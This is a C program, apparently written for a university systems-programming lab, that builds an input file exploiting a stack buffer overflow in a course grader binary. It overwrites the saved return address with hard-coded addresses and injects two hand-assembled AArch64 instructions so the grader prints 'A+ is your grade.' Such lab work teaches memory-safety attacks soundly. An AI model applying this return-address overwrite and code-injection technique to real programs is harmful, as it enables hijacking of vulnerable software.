/*--------------------------------------------------------------------*/
/* createdataAplus.c                                                  */
/* Author: Zashaan Shaik                                              */
/*--------------------------------------------------------------------*/

/* Produces a file called dataAplus with the student name, a string end
byte, padding to help overrun the stack, and a set of machine code that
allows for a custom string to be put into x0 and then jump down to the
print statement. this is done starting by the overwrite of getName's 
stored x30, pointing to the new machine language to be excecuted */
#include "miniassembler.h"
#include <stdio.h>
#include <stdlib.h>

/* main method that takes in no command-line arguements and reads in no
inputs. it creates the file dataAplus that contains the name to be fed 
into the grader program. it also writes to stderr in the case where the
file is not created successfully. in either case nothing is written to 
stdout. will return EXIT_SUCCESS if success and EXIT_FAILURE when it 
fails */
int main(void) {
    /* variable for the file */
    FILE *pCreatedFile;

    /* variables to store important addresses */
    unsigned long ulNameAddy;
    unsigned long ulStringAddy;
    unsigned long ulPrintAddy;
    
    /* variable to store the actual instruction */
    unsigned int uiIntsr;

    /* creates the initial file */
    pCreatedFile = fopen("dataAplus", "wb");

    /* stores the correct address in the variables */
    ulNameAddy = 0x420058UL;
    /* bottom line of that print block because need custom string */
    ulPrintAddy = 0x4008acUL;
    /* this is after my name and the machine code */
    ulStringAddy = ulNameAddy + 24;

    /* checks if the file has been created properly */
    if (pCreatedFile == NULL) {
        fprintf(stderr, "dataAplus file not created properly at first");
        return EXIT_FAILURE;
    }

/*--------------------------------------------------------------------*/
    /* writes the name into the dataAplus file. returns
    EXIT_FAILURE if not done properly 13 bytes printed */ 
    if(fputs("Zashaan Shaik", pCreatedFile) == -1) {
        fprintf(stderr, "dataAplus file not populated properly");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

    /* writes the string end char into the dataAplus file. returns
    EXIT_FAILURE if not done properly 14 bytes printed so far */
    if(fputc('\0', pCreatedFile) == -1) {
        fprintf(stderr, "dataAplus file string end char add failed");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

    /* writes one padding char into the dataAplus file. returns
    EXIT_FAILURE if not done properly 16 bytes printed so far */
    if(fputs("st", pCreatedFile) == -1) {
        fprintf(stderr, "dataAplus post name padding failed");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

    /* need to update the value of ulNameAddy now since this is added */
    ulNameAddy += 16;

/*--------------------------------------------------------------------*/
    /* this part is the part that adds the machine code */
    /* adr x0, string */
    uiIntsr = MiniAssembler_adr(0, ulStringAddy, ulNameAddy);
    /* checks that it has been written properly */
    if(fwrite(&uiIntsr, sizeof(uiIntsr), 1, pCreatedFile) != 1) {
        fprintf(stderr, "error in adr write to file");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

    /* b 0x4008ac */
    uiIntsr = MiniAssembler_b(ulPrintAddy, ulNameAddy + 12);
    /* checks that it has been written properly */
    if(fwrite(&uiIntsr, sizeof(uiIntsr), 1, pCreatedFile) != 1) {
        fprintf(stderr, "error in a write to file");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

    /* by this point 24 bytes have been written */

/*--------------------------------------------------------------------*/

    /* writes the custom string into the dataAplus file. returns
    EXIT_FAILURE if not done properly 42 characters printed total */
    if(fputs("A+ is your grade.\n", pCreatedFile) == -1) {
        fprintf(stderr, "dataAplus file custom string failed");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

    /* writes the string end char into the dataAplus file. returns
    EXIT_FAILURE if not done properly 43 bytes printed so far */
    if(fputc('\0', pCreatedFile) == -1) {
        fprintf(stderr, "dataAplus file string end char add failed");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

/*--------------------------------------------------------------------*/

    /* writes the padding into the dataAplus file. returns
    EXIT_FAILURE if not done properly 48 characters printed total */
    if(fputs("steph", pCreatedFile) == -1) {
        fprintf(stderr, "dataAplus file padding add failed");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

    /* adds the address that should be fed into the x30 position */
    if(fwrite(&ulNameAddy, sizeof(ulNameAddy), 1, pCreatedFile) != 1) {
        fprintf(stderr, "population of the target address failed");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

    /* closes the file now and printes and error if not done properly */
    if(fclose(pCreatedFile) == -1) {
        fprintf(stderr, "dataAplus file not closed properly");
        return EXIT_FAILURE;
    }

    /* if got here then file has been created successfully */
    return EXIT_SUCCESS;
}